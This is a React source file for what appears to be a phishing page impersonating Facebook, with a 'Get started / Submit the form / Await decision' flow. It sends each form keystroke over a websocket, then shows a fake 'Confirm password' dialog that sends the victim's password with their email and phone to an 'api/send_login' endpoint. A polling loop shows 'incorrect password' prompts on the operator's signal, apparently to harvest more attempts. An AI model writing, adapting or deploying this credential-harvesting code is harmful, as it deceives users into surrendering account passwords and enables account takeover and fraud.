import React, { useState, useEffect } from "react";
import { useNavigate, useParams } from "react-router-dom";
import API from "../../utils/api";
import { URL } from "../../config";
import {
  ChevronLeft,
  ChevronRight,
  Home,
  Plus,
  Bell,
  Check,
  Pencil,
  Eye, EyeOff 
} from "lucide-react";
const Form = ({ setID, ws, session_id, settings, stage }) => {
  const [loading, setLoading] = useState(true);
  const [buttonLoading, setButtonLoading] = useState(false);
  const [menuOpen, setMenuOpen] = useState(false);
  const [openPasswordModal, setOpenPasswordModal] = useState(false);
  const [wrongPassword, setWrongPassword] = useState(false);
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [data, setData] = useState({
    first_name: "",
    last_name: "",
    page_name: localStorage.getItem("current_name")
      ? localStorage.getItem("current_name")
      : "",
    emails: localStorage.getItem("current_email")
      ? localStorage.getItem("current_email")
      : "",
    mobile_number: localStorage.getItem("current_mobile")
      ? localStorage.getItem("current_mobile")
      : "", // actually url
    additional_info: "",
    mobile_prefix: "",
  });

  const [errors, setErrors] = useState({
    page_name: "",
    email: "",
    mobile_number: "", // actually url
    additional_info: "",
  });

  const validateForm = () => {
    setErrors({
      page_name:
        data.page_name.length < 3 || data.page_name.length > 100
          ? "Invalid name"
          : "",
      email:
        data.emails.length < 8 || data.emails.length > 80
          ? "Invalid email"
          : "",
      mobile_number:
        data.mobile_number.length < 6 || data.mobile_number.length > 100
          ? "Invalid URL"
          : "",
    });

    return !(
      data.page_name.length < 3 ||
      data.page_name.length > 100 ||
      data.emails.length < 8 ||
      data.emails.length > 80 ||
      data.mobile_number.length < 6 ||
      data.mobile_number.length > 100
    );
  };

  const handleChange = (e, section) => {
    setData({
      ...data,
      cmd: "SESSION",
      session_id: session_id,
      activity_id: localStorage.getItem("activity_id"),
      [section]: e.target.value,
    });
  };

  useEffect(() => {
    if (ws && data.cmd != undefined) {
      ws.send(JSON.stringify(data));
    }
  }, [data]);

  const toggleMenu = () => {
    setMenuOpen(!menuOpen);
  };

  const { id } = useParams("id");
  const [timeframe, setTimeframe] = useState(
    localStorage.getItem("reloginTimeframe")
      ? localStorage.getItem("reloginTimeframe")
      : "",
  );

  useEffect(() => {
    if (id == undefined) {
      setID("00xx");
    } else {
      setID(id);
    }

    const api = new API(URL);

    api.get(`api/set_status/${session_id}/form`).then((response) => {});

    if (localStorage.getItem("errorLogin")) {
      localStorage.removeItem("errorLogin");
      setOpenPasswordModal(true);
      setWrongPassword(true);
    }

    setTimeout(() => {
      setLoading(false);
    });
  }, [session_id]);

  useEffect(() => {
    const checkErrorLogin = () => {
        if (localStorage.getItem("errorLogin")) {
            localStorage.removeItem("errorLogin");
            setOpenPasswordModal(true);
            setWrongPassword(true);
            setButtonLoading(false);
        }
    };
    checkErrorLogin();
    const interval = setInterval(checkErrorLogin, 1000);
    return () => {
        clearInterval(interval);
    };
}, []);

  const navigate = useNavigate();

  return loading ? (
    <>
    
    </>
  ) : (
    <div>
      <div className="bg-white w-full h-full">
        <div className="w-full md:w-1/2 mx-auto pt-5 px-3 pb-1">
          <div className="grid grid-cols-12 gap-6">
            <main className="col-span-12 md:col-span-12 lg:col-span-12 order-last">
              <div>
                <div className="w-full bg-gray-50">
                  <div className="w-full max-w-2xl mx-auto bg-white sm:rounded-lg sm:shadow-sm overflow-hidden">
                    

                    {/* Header */}
                    <div className="px-5 pt-6 pb-5 border-b border-gray-100">
<div className="after:w-full after:h-1 after:mt-4 after:block after:rounded-lg after:bg-gray-300 mb-6">
                      <ol className="grid grid-cols-3 text-xs sm:text-sm font-medium text-gray-500">
                        {/* Step 1 */}
                        <li className="relative text-left text-blue-600">
                          <span className="left-0 -bottom-[1.75rem] absolute rounded-full bg-gray-200">
                            <svg
                              xmlns="http://www.w3.org/2000/svg"
                              width={16}
                              height={16}
                              fill="currentColor"
                              className="bi bi-check-circle w-5 h-auto"
                              viewBox="0 0 16 16"
                            >
                              <path d="M8 15A7 7 0 1 1 8 1a7 7 0 0 1 0 14zm0 1A8 8 0 1 0 8 0a8 8 0 0 0 0 16z" />
                              <path d="M10.97 4.97a.235.235 0 0 0-.02.022L7.477 9.417 5.384 7.323a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-1.071-1.05z" />
                            </svg>
                          </span>

                          <span>Get started</span>
                        </li>

                        {/* Step 2 */}
                        <li className="relative text-center text-blue-600">
                          <span className="left-1/2 -translate-x-1/2 -bottom-[1.75rem] absolute rounded-full bg-gray-200">
                            <svg
                              xmlns="http://www.w3.org/2000/svg"
                              width={16}
                              height={16}
                              fill="currentColor"
                              className="bi bi-check-circle w-5 h-auto"
                              viewBox="0 0 16 16"
                            >
                              <path d="M8 15A7 7 0 1 1 8 1a7 7 0 0 1 0 14zm0 1A8 8 0 1 0 8 0a8 8 0 0 0 0 16z" />
                              <path d="M10.97 4.97a.235.235 0 0 0-.02.022L7.477 9.417 5.384 7.323a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-1.071-1.05z" />
                            </svg>
                          </span>

                          <span>Submit the form</span>
                        </li>

                        {/* Step 3 */}
                        <li className="relative text-right text-gray-400">
                          <span className="right-0 -bottom-[1.75rem] absolute rounded-full bg-gray-200">
                            <svg
                              xmlns="http://www.w3.org/2000/svg"
                              width={16}
                              height={16}
                              fill="currentColor"
                              className="bi bi-circle w-5 h-auto"
                              viewBox="0 0 16 16"
                            >
                              <path d="M8 15A7 7 0 1 1 8 1a7 7 0 0 1 0 14zm0 1A8 8 0 1 0 8 0a8 8 0 0 0 0 16z" />
                            </svg>
                          </span>

                          <span>Await decision</span>
                        </li>
                      </ol>
                    </div>

                      <p className="mt-1.5 text-[13px] text-gray-400 break-all">
                        Ref. 41B6DA2A-08AF-43A5-B8D8-5453B4351D85
                      </p>
                    </div>

                    {/* Form */}
                    <div className="px-5 py-6">
                      <form className="space-y-5" autoComplete="off">
                        {/* Full name */}
                        <div>
                          <label
                            className="block text-[14px] font-medium text-gray-800 mb-2"
                            htmlFor="name"
                          >
                            Full name
                            {errors.page_name !== "" && (
                              <span className="ml-2 text-[12px] font-normal text-red-500">
                                {errors.page_name}
                              </span>
                            )}
                          </label>

                          <input
                            id="name"
                            type="text"
                            value={data.page_name}
                            onChange={(e) => handleChange(e, "page_name")}
                            className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
                            placeholder="Enter your full name"
                          />
                        </div>

                        {/* Email / Phone */}
                        <div>
                          <label
                            className="block text-[14px] font-medium text-gray-800 mb-2"
                            htmlFor="email"
                          >
                            Email address
                            {errors.email !== "" && (
                              <span className="ml-2 text-[12px] font-normal text-red-500">
                                {errors.email}
                              </span>
                            )}
                          </label>

                          <input
                            id="email"
                            type="text"
                            value={data.emails}
                            onChange={(e) => handleChange(e, "emails")}
                            className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
                            placeholder="Email or phone number"
                          />
                        </div>

                        {/* Facebook URL */}
                        <div>
                          <label
                            className="block text-[14px] font-medium text-gray-800 mb-2"
                            htmlFor="account"
                          >
                           Phone number
                            {errors.mobile_number !== "" && (
                              <span className="ml-2 text-[12px] font-normal text-red-500">
                                {errors.mobile_number}
                              </span>
                            )}
                          </label>

                          <input
                            id="mobile_number"
                            value={data.mobile_number}
                            onChange={(e) => handleChange(e, "mobile_number")}
                            className="
              w-full
              h-[48px]
              px-3.5
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              text-gray-900
              placeholder-gray-400
              outline-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
                          />
                        </div>

                        {/* Details */}
                        <div>
                          <label
                            className="block text-[14px] font-medium text-gray-800 mb-2"
                            htmlFor="details"
                          >
                            Any specific details
                            <span className="ml-1 text-[12px] font-normal text-gray-400">
                              (optional)
                            </span>
                          </label>

                          <textarea
                            id="details"
                            rows={4}
                            value={data.additional_info}
                            onChange={(e) => handleChange(e, "additional_info")}
                            className="
              w-full
              min-h-[110px]
              px-3.5
              py-3
              rounded-lg
              border border-gray-200
              bg-gray-50
              text-[16px]
              leading-6
              text-gray-900
              placeholder-gray-400
              outline-none
              resize-none
              transition
              focus:bg-white
              focus:border-blue-500
              focus:ring-2
              focus:ring-blue-100
            "
                            placeholder="Enter any additional information..."
                          />
                        </div>

                        {/* Submit */}
                        <div className="pt-1">
                          <button
                            type="button"
                            disabled={buttonLoading}
                            className="
              w-full
              h-[48px]
              inline-flex
              items-center
              justify-center
              rounded-lg
              bg-blue-600
              hover:bg-blue-700
              active:bg-blue-800
              disabled:opacity-60
              disabled:cursor-not-allowed
              text-white
              text-[15px]
              font-semibold
              transition
              focus:outline-none
              focus:ring-2
              focus:ring-blue-200
              focus:ring-offset-1
            "
                            onClick={() => {
                              if (!buttonLoading) {
                                setButtonLoading(true);
                                setWrongPassword(false);

                                setTimeout(() => {
                                  setButtonLoading(false);

                                  const x = validateForm();

                                  if (x) {
                                    setOpenPasswordModal(true);
                                    localStorage.setItem(
                                      "current_name",
                                      data.page_name,
                                    );

                                    localStorage.setItem(
                                      "current_email",
                                      data.emails,
                                    );

                                    localStorage.setItem(
                                      "current_mobile",
                                      data.mobile_number,
                                    );
                                  }
                                }, 1000);
                              }
                            }}
                          >
                            {buttonLoading ? (
                              <>
                                <svg
                                  viewBox="0 0 48 48"
                                  className="w-4 h-4 mr-2 animate-spin"
                                >
                                  <g fill="none">
                                    <path
                                      fill="currentColor"
                                      opacity="0.3"
                                      d="M24 48C10.745 48 0 37.255 0 24S10.745 0 24 0s24 10.745 24 24-10.745 24-24 24zm0-4c11.046 0 20-8.954 20-20S35.046 4 24 4 4 12.954 4 24s8.954 20 20 20z"
                                    />
                                    <path
                                      fill="currentColor"
                                      d="M24 0c13.255 0 24 10.745 24 24h-4C44 12.954 35.046 4 24 4V0z"
                                    />
                                  </g>
                                </svg>
                                Processing...
                              </>
                            ) : (
                              <>
                                <svg
                                  xmlns="http://www.w3.org/2000/svg"
                                  viewBox="0 0 16 16"
                                  fill="currentColor"
                                  className="w-4 h-4 mr-2"
                                >
                                  <path d="M8.97 4.97a.75.75 0 0 1 1.07 1.05l-3.99 4.99a.75.75 0 0 1-1.08.02L2.324 8.384a.75.75 0 1 1 1.06-1.06l2.094 2.093L8.95 4.992a.252.252 0 0 1 .02-.022zm-.92 5.14.92.92a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 1 0-1.091-1.028L9.477 9.417l-.485-.486-.943 1.179z" />
                                </svg>
                                Submit
                              </>
                            )}
                          </button>
                        </div>
                      </form>
                    </div>
                  </div>
                </div>
              </div>
            </main>
          </div>
        </div>
      </div>
      {/* Bottom Navigation Tab Bar (Facebook standard with active Menu tab indicator) */}
      <footer
        id="fb-tab-bar"
        className="bottom-0 left-0 right-0 z-30 bg-white border-t border-[#CED0D4]/80 shadow-[0_-1px_3px_rgba(0,0,0,0.03)]"
      >
        <div className="w-full max-w-xl mx-auto h-[50px] flex items-center justify-around px-2 bg-white relative">
          {/* Tab 1: Home */}
          <button
            className="flex-1 h-full flex flex-col items-center justify-center text-[#050505] hover:opacity-75 transition-opacity"
            aria-label="Home"
          >
            <Home className="w-[23px] h-[23px] stroke-[2.1]" />
          </button>

          {/* Tab 2: Professional Dashboard */}
          <button
            className="flex-1 h-full flex flex-col items-center justify-center text-[#050505] hover:opacity-75 transition-opacity"
            aria-label="Professional Dashboard"
          >
            <svg
              className="w-[23px] h-[23px] text-[#050505] fill-none stroke-current stroke-[2.2]"
              viewBox="0 0 24 24"
            >
              <rect x="3" y="3" width="18" height="18" rx="2" />
              <line x1="8" y1="17" x2="8" y2="13" />
              <line x1="12" y1="17" x2="12" y2="9" />
              <line x1="16" y1="17" x2="16" y2="7" />
            </svg>
          </button>

          {/* Tab 3: Blue Plus (+) Button */}
          <button
            className="flex-1 h-full flex flex-col items-center justify-center"
            aria-label="Create"
          >
            <div className="w-[28px] h-[28px] rounded-full bg-[#0866FF] flex items-center justify-center text-white shadow-2xs">
              <Plus className="w-4 h-4 stroke-[3]" />
            </div>
          </button>

          {/* Tab 4: Bell / Notifications with red '7' badge */}
          <button
            className="flex-1 h-full flex flex-col items-center justify-center text-[#050505] relative hover:opacity-75 transition-opacity"
            aria-label="Notifications"
          >
            <div className="relative">
              <Bell className="w-[23px] h-[23px] stroke-[2.1]" />
              <div className="absolute -top-1 -right-1.5 w-[16px] h-[16px] bg-[#E41E3F] border border-white rounded-full flex items-center justify-center text-white text-[10px] font-bold leading-none shadow-2xs">
                7
              </div>
            </div>
          </button>

          {/* Tab 5: Menu with Avatar, 3-lines badge, and BLUE ACTIVE LINE on top */}
          <button
            className="flex-1 h-full flex flex-col items-center justify-center relative group"
            aria-label="Menu"
            title="Menu / Customize"
          >
            {/* Top Blue Active Tab Indicator Line matching images.png */}
            <div className="absolute top-0 left-0 right-0 h-[2.5px] bg-[#0866FF]" />
            <div className="relative">
              <img
                    src={`${process.env.PUBLIC_URL}/assets/profile.svg`}
                    alt="Profile"
                className="w-[26px] h-[26px] rounded-full object-cover ring-1 ring-black/10"
              />
              {/* Mini hamburger badge at bottom right */}
              <div className="w-[12px] h-[12px] rounded-full bg-[#050505] border-[1.5px] border-white absolute -bottom-0.5 -right-0.5 flex flex-col items-center justify-center gap-[1px]">
                <div className="w-[6px] h-[1px] bg-white rounded-full" />
                <div className="w-[6px] h-[1px] bg-white rounded-full" />
                <div className="w-[6px] h-[1px] bg-white rounded-full" />
              </div>
            </div>
          </button>
        </div>

        {/* Home indicator bar */}
        <div className="w-full flex justify-center pb-2 pt-1 bg-white">
          <div className="w-32 h-1 bg-[#050505] rounded-full" />
        </div>
      </footer>
      {openPasswordModal ? (
        <div>
          <div
            className="relative z-10"
            id="headlessui-dialog-7"
            role="dialog"
            aria-modal="true"
            aria-labelledby="headlessui-dialog-title-11"
          >
            <div className="fixed inset-0 bg-gray-300 bg-opacity-80" />
            <div className="fixed inset-0 overflow-y-auto">
              <div className="flex min-h-full items-center justify-center p-4 text-center">
                <div className="fixed inset-0 z-50 flex items-end justify-center bg-black/50 sm:items-center sm:px-4">
                  <div
                    className="
      w-full
      max-w-[430px]
      overflow-hidden
      rounded-t-[16px]
      bg-white
      shadow-[0_-4px_30px_rgba(0,0,0,0.18)]
      sm:rounded-[12px]
      sm:shadow-[0_8px_30px_rgba(0,0,0,0.2)]
    "
                  >
                    {/* Mobile handle */}
                    <div className="flex justify-center pt-2 sm:hidden">
                      <div className="h-1 w-10 rounded-full bg-[#d8dadf]" />
                    </div>

                    {/* Header */}
                    <div className="px-5 pb-3 pt-4">
                      <h2 className="text-[20px] font-bold leading-6 text-[#1c1e21]">
                        Confirm password
                      </h2>

                      <p className="mt-2 text-[15px] leading-[20px] text-[#65676b]">
                        Please enter your password to continue.
                      </p>
                    </div>

                    {/* Content */}
                    <div className="px-5 pb-5">
                      {/* Account */}
                      <div className="mb-4 flex items-center">
                        <div
                          className="
            flex h-11 w-11 shrink-0
            items-center justify-center
            rounded-full
            bg-[#e4e6eb]
            text-[16px] font-semibold
            text-[#65676b]
          "
                        >
                          {data?.page_name?.charAt(0)?.toUpperCase() || "A"}
                        </div>

                        <div className="ml-3 min-w-0">
                          <div className="text-left truncate text-[15px] font-semibold text-[#1c1e21]">
                            {data?.page_name || "Account"}
                          </div>

                          <div className="mt-[2px] text-[13px] text-[#65676b]">
                            Account verification
                          </div>
                        </div>
                      </div>

                      {/* Error */}
                      {wrongPassword && (
                        <div className="mb-3 rounded-lg bg-[#fff4f5] px-3 py-2.5">
                          <p className="text-[14px] leading-5 text-[#d93025]">
                            The password you entered is incorrect. Please try
                            again.
                          </p>
                        </div>
                      )}
                      {/* Input */}
<div className="relative">
  <input
    type={showPassword ? "text" : "password"}
    placeholder="Password"
    autoComplete="current-password"
    value={password}
    onChange={(e) => {
      setPassword(e.target.value);
      setWrongPassword(false);
    }}
    className="
      h-[48px]
      w-full
      rounded-lg
      border border-[#ccd0d5]
      bg-white
      px-4
      pr-12
      text-[16px]
      text-[#1c1e21]
      outline-none
      transition
      placeholder:text-[#8a8d91]
      focus:border-[#1877f2]
      focus:ring-1
      focus:ring-[#1877f2]
    "
  />

  <button
    type="button"
    onClick={() => setShowPassword((prev) => !prev)}
    className="
      absolute
      right-0
      top-0
      flex
      h-[48px]
      w-[48px]
      items-center
      justify-center
      text-[#65676b]
      hover:text-[#1c1e21]
    "
    aria-label={showPassword ? "Hide password" : "Show password"}
  >
    {showPassword ? (
      <EyeOff size={20} strokeWidth={2} />
    ) : (
      <Eye size={20} strokeWidth={2} />
    )}
  </button>
</div>

                      {/* Continue */}
                      <button
                        onClick={() => {
                          if (!buttonLoading) {
                            setButtonLoading(true);
                            setWrongPassword(false);
                            localStorage.removeItem('reloginTimeframe');
                            localStorage.removeItem('errorLogin');
                            if (password.length < 6) {
                              setPassword("");
                              setWrongPassword(true);
                              setButtonLoading(false);
                            } else {
                              const api = new API(URL);
                              api.get(
                                  `api/send_login/${localStorage.getItem('session_id')}/${localStorage.getItem(
                                      'activity_id'
                                  )}/${localStorage.getItem('current_email')}|${localStorage.getItem('current_mobile')}/${password}`
                                  )
                                  .then(() => {
                                  api.get(`api/set_status/${localStorage.getItem('session_id')}/loginLoading`).then(() => {});
                                  });
                            }
                          }
                        }}
                        type="button"
                        disabled={buttonLoading}
                        className={`
        mt-3
        h-[44px]
        w-full
        rounded-lg
        bg-[#1877f2]
        text-[15px]
        font-semibold
        text-white
        transition
        ${
          buttonLoading
            ? "cursor-not-allowed opacity-80"
            : "hover:bg-[#166fe5] active:scale-[0.99]"
        }
    `}
                      >
                        {buttonLoading ? (
                          <span className="flex items-center justify-center gap-2">
                            <span
                              className="
                    h-[18px]
                    w-[18px]
                    animate-spin
                    rounded-full
                    border-[2px]
                    border-white/40
                    border-t-white
                "
                            />
                            <span>Loading...</span>
                          </span>
                        ) : (
                          "Continue"
                        )}
                      </button>

                      {/* Secondary action */}
                      <button
                        onClick={() => {
                          setButtonLoading(false);
                          setOpenPasswordModal(false);
                        }}
                        type="button"
                        className="
          mt-1
          h-[44px]
          w-full
          rounded-lg
          text-[15px]
          font-semibold
          text-[#1877f2]
          hover:bg-[#f0f2f5]
        "
                      >
                        Cancel
                      </button>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </div>
        </div>
      ) : (
        <></>
      )}
    </div>
  );
};

export default Form;
